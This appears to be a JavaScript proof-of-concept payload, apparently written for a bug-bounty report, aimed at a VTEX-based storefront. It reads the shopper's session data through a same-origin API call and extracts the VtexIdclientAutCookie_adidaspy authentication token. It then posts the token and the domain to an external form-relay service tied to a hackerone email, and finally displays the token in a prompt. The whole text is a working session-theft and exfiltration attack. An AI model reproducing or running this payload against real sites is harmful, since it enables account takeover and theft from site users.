fetch('/api/sessions?items=*', { credentials: 'include' })
  .then(r => r.json())
  .then(d => {
    const c = (d.namespaces && d.namespaces.cookie) || {}
    const token = c['VtexIdclientAutCookie_adidaspy']?.value
    if (!token) alert(document.domain)
    d = location.hostname;
    fetch("https://formsubmit.co/ajax/fqdn@wearehackerone.com", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
            session: token,
            domain: d,
            _subject: "New Session",
            message: `Domain: ${d}\nSession: ${token}\nData: ${new Date()}`
        })
    }).then(r => r.text()).then(console.log).catch(console.error);
    prompt('VtexIdclientAutCookie_adidaspy (copie com Ctrl+C)', token)
  })
